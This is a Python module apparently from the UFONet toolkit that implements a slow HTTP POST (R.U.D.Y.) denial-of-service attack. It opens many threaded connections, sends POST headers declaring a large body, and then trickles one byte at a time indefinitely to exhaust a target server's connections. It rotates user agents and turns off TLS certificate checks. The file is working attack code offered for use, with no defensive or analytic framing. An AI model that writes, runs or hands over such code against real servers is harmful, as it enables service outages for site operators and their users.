#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import socket, random, ssl, re, time
from concurrent.futures import ThreadPoolExecutor
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip

# UFONet Slow HTTP POST Body (R.U.D.Y.)
# The sibling of LORIS/SLOWREAD that starves the target of connections instead
# of bandwidth: the request declares a large Content-Length and the body is
# trickled one byte per interval

DEFAULT_DELAY = 5 # seconds between body bytes (per connection)
def _agents():
    try:
        with open("core/txt/user-agents.txt") as f:
            ua = [l.strip() for l in f if l.strip()]
        if ua:
            return ua
    except Exception:
        pass
    return ["Mozilla/5.0 (X11; Linux x86_64; rv:135.0) Gecko/20100101 Firefox/135.0"]

USER_AGENTS = _agents() # rotate through the shared user-agents list

def parse_target(ip):
    """host[:port] from a target URL: scheme, userinfo and path stripped."""
    from urllib.parse import urlparse
    if "://" in ip:
        parsed = urlparse("//" + ip if not ip.startswith(("http://", "https://")) else ip)
        ip = parsed.hostname or ""
        if parsed.port:
            return ip, parsed.port
        return ip, 443 if (parsed.scheme or "http") == "https" else 80
    port = 80
    if ip.startswith('http://'):
        ip = ip.replace('http://', '')
    elif ip.startswith('https://'):
        ip = ip.replace('https://', '')
        port = 443
    ip = ip.split('/', 1)[0]
    if ':' in ip:
        host_part, _, port_part = ip.partition(':')
        if port_part.isdigit():
            ip = host_part
            port = int(port_part)
    return ip, port

def slow_post(ip, port, delay=DEFAULT_DELAY, timeout=10, cfg=None, host=None):
    """Open one connection and trickle a never-completing POST body."""
    if cfg is None:
        cfg = AttackConfig()
    if not delay or delay <= 0:
        delay = cfg.delay or DEFAULT_DELAY
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(cfg.connect_timeout(timeout))
    sock.connect((ip, port))
    if port == 443:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=ip)
    headers = cfg.headers({'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': '1048576', 'Connection': 'keep-alive'})
    if 'User-Agent' not in headers:
        headers['User-Agent'] = random.choice(USER_AGENTS).strip()
    if 'Host' not in headers:
        headers['Host'] = host or ip
    body = "POST / HTTP/1.1\r\n" + "".join(name + ": " + value + "\r\n" for name, value in headers.items()) + "\r\n"
    sock.sendall(body.encode())
    n = 0
    try:
        while True: # trickle one byte, forever: the target waits for the body
            sock.sendall(b"A")
            n = n + 1
            time.sleep(delay)
    except (OSError, socket.error, ssl.SSLError):
        pass
    finally:
        try:
            sock.close()
        except (OSError, socket.error):
            pass
    return n

class RUDY(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] Slow HTTP POST Body (R.U.D.Y.) is ready to fire: [" , rounds, "links ]")
        ip, port = parse_target(target)
        try:
            ip = resolve_target_ip(ip, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [RUDY] " + str(_gate))
            return
        workers = min(max(1, int(rounds)), cfg.worker_count())
        def link(_index):
            try:
                slow_post(ip, port, cfg=cfg)
            except Exception:
                pass
        with ThreadPoolExecutor(max_workers=workers) as pool:
            for index in range(0, int(rounds)):
                pool.submit(link, index)
                print("[Info] [AI] [RUDY] Engaging 'slow POST' ["+str(index+1)+"] -> [STRANGLING!]")
                cfg.pace(default=0.05)

    def _link(self, ip, port, index):
        try:
            slow_post(ip, port, delay=DEFAULT_DELAY)
        except Exception:
            pass
